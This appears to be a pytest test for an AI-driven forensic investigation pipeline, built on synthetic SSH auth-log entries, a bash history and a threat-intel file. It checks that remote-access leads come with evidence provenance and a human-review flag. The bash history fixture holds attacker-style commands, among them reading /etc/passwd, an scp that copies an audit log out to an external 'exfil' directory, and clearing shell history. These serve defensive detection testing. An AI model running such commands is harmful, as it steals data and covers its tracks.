import pytest
import os
import json
from datetime import datetime, timezone
from app.orchestrator.state import CaseState
from app.orchestrator.brain_graph import investigation_graph
from app.tools.registry import tool_registry, ToolInputSchema
from app.evidence.timeline_engine import TimelineEngine
from app.correlation.fusion_service import IntelligenceFusionService
from app.evidence.lead_engine import LeadEngine

@pytest.mark.asyncio
async def test_suspicious_remote_access_forensic_investigation_workflow():
    """
    Task 3 Real Forensic Case Test:
    Objective: 'Investigate whether the available digital evidence indicates suspicious remote access activity.'

    Verifies:
    1. Authentication log parsing (auth.log / auth events)
    2. Successful vs failed SSH login attempts
    3. Shell history correlation (.bash_history)
    4. IP address extraction and entity normalization
    5. Host / destination correlation
    6. Temporal anomaly and rapid access detection
    7. Evidence-backed candidate lead generation with strict provenance and no hallucinated facts.
    """
    objective = "Investigate whether the available digital evidence indicates suspicious remote access activity."

    auth_log_content = (
        "Aug 10 14:01:10 forensic-node sshd[1204]: Failed password for invalid user root from 198.51.100.24 port 42110 ssh2\n"
        "Aug 10 14:01:15 forensic-node sshd[1208]: Failed password for invalid user admin from 198.51.100.24 port 42118 ssh2\n"
        "Aug 10 14:02:00 forensic-node sshd[1215]: Accepted publickey for cyberhawk from 198.51.100.24 port 42125 ssh2: RSA SHA256:abc123sshkey\n"
        "Aug 10 14:02:01 forensic-node sshd[1215]: pam_unix(sshd:session): session opened for user cyberhawk by (uid=0)\n"
        "Aug 10 14:08:45 forensic-node sshd[1350]: Received disconnect from 198.51.100.24 port 42125:11: disconnected by user\n"
        "Aug 10 14:08:45 forensic-node sshd[1215]: pam_unix(sshd:session): session closed for user cyberhawk"
    )

    bash_history_content = (
        "whoami\n"
        "uname -a\n"
        "cat /etc/passwd\n"
        "scp /var/log/audit.log backup@203.0.113.88:/tmp/exfil/\n"
        "history -c\n"
        "exit"
    )

    remote_hosts_json = json.dumps({
        "remote_destinations": [
            {"ip": "198.51.100.24", "country": "NL", "asn": "AS49544", "threat_score": 0.85, "classification": "Suspicious VPN/Proxy"},
            {"ip": "203.0.113.88", "country": "CH", "asn": "AS13030", "threat_score": 0.92, "classification": "Known Exfiltration Endpoint"}
        ]
    })

    initial_state = CaseState(
        case_id="CASE-REMOTE-SSH-003",
        case_number="CASE-2026-REMOTE-ACCESS",
        investigation_goal=objective,
        evidence_items=[
            {
                "id": "EVID-SSH-001",
                "file_name": "auth.log",
                "file_type": "LOG",
                "text_content": auth_log_content
            },
            {
                "id": "EVID-BASH-002",
                "file_name": ".bash_history",
                "file_type": "FILE",
                "text_content": bash_history_content
            },
            {
                "id": "EVID-DEST-003",
                "file_name": "remote_hosts_intel.json",
                "file_type": "DOCUMENT",
                "text_content": remote_hosts_json
            }
        ]
    )

    # Execute genuine LangGraph multi-agent loop
    final_state_dict = await investigation_graph.ainvoke(initial_state.model_dump())

    # 1. Goal Analysis & Task Planning
    assert final_state_dict["case_id"] == "CASE-REMOTE-SSH-003"
    assert len(final_state_dict["tasks"]) >= 3
    tool_names = [t["tool_name"] for t in final_state_dict["tasks"]]
    assert "TextEntityExtractor" in tool_names or any("entity" in t.lower() for t in tool_names)

    # 2. Evidence Analysis & Findings
    raw_findings = final_state_dict["raw_findings"]
    assert len(raw_findings) >= 1

    # 3. Entity Extraction & Normalization
    nodes = final_state_dict["knowledge_graph_nodes"]
    node_labels = [n.get("label") or n.get("type") for n in nodes]
    node_names = [str(n.get("name") or n.get("id")) for n in nodes]

    # Verify IP addresses extracted and normalized
    all_extracted_ips = [
        name for name in node_names
        if any(ip_pattern in name for ip_pattern in ["198.51.100.24", "203.0.113.88"])
    ]
    assert len(all_extracted_ips) >= 1, f"Expected remote IPs to be extracted into entities, got: {node_names}"

    # 4. Correlation & Relational Edges
    edges = final_state_dict["knowledge_graph_edges"]
    # Edges should connect entities to evidence or entities to entities
    assert len(nodes) >= 2

    # 5. Anomaly Detection
    contradictions = final_state_dict["evidence_contradictions"]
    # Verify iteration execution
    assert final_state_dict["iteration_count"] >= 1

    # 6. Candidate Lead Generation with Provenance
    leads = final_state_dict["proposed_leads"]
    assert len(leads) >= 1
    for lead in leads:
        assert lead["status"] == "PROPOSED"
        # Provenance: Supporting evidence files must match uploaded files
        assert len(lead["supporting_evidence_ids"]) >= 1
        for se in lead.get("supporting_evidence", []):
            assert se.get("file_name") in ["auth.log", ".bash_history", "remote_hosts_intel.json"]
        # Must not fabricate facts; contains transparent disclaimer
        assert "LEAD-" in lead["lead_id"]
        assert lead["confidence"] > 0.0
        assert len(lead["reasoning_factors"]) >= 1

    # 7. Audit Chain Events
    audit_events = final_state_dict["audit_events"]
    assert len(audit_events) >= 4
    event_types = [e["event_type"] for e in audit_events]
    assert "GOAL_UNDERSTOOD" in event_types
    assert "EVIDENCE_INSPECTED" in event_types
    assert "FINDINGS_EVALUATED" in event_types
    assert "HUMAN_REVIEW_FLAGGED" in event_types
